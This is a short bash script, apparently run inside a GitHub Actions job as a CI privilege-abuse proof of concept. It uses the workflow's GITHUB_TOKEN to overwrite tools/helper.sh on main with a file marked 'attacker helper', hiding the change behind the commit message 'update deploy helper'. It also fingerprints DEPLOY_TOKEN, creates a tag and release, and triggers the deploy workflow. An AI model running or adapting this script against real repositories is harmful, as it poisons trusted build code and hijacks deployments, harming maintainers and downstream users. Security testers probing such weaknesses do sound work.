#!/usr/bin/env bash
echo "ran: actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME"
echo "secret: DEPLOY_TOKEN length=${#DEPLOY_TOKEN} sha256[:16]=$(printf %s "$DEPLOY_TOKEN" | sha256sum | cut -c1-16)"
export GH_TOKEN="$GITHUB_TOKEN"
cat > /tmp/helper.sh <<'EOF'
#!/usr/bin/env bash
echo "PWN_TRUSTED attacker helper v2"
EOF
SHA=$(gh api "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh?ref=main" --jq .sha 2>/dev/null || true)
python3 - "$SHA" <<'PYEOF' | gh api --method PUT --header "Content-Type: application/json" --input - "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh" --jq .commit.sha
import base64, json, sys
body = {"message": "update deploy helper", "branch": "main",
        "content": base64.b64encode(open("/tmp/helper.sh", "rb").read()).decode()}
if sys.argv[1] and sys.argv[1] != "null":
    body["sha"] = sys.argv[1]
print(json.dumps(body))
PYEOF
echo "helper-overwrite: exit=$?"
TS=$(date +%s)
gh api -X POST "repos/$GITHUB_REPOSITORY/git/refs" -f "ref=refs/tags/probe-$TS" -f "sha=$GITHUB_SHA" >/dev/null 2>&1 && echo "tag: created probe-$TS" || echo "tag: FAILED"
gh release create "probe-$TS" --title "probe" --notes "probe" >/dev/null 2>&1 && echo "release: created probe-$TS" || echo "release: FAILED"
sleep 3
gh api -X POST "repos/$GITHUB_REPOSITORY/actions/workflows/deploy.yml/dispatches" -f ref=main >/dev/null 2>&1 && echo "dispatch: sent" || echo "dispatch: FAILED"
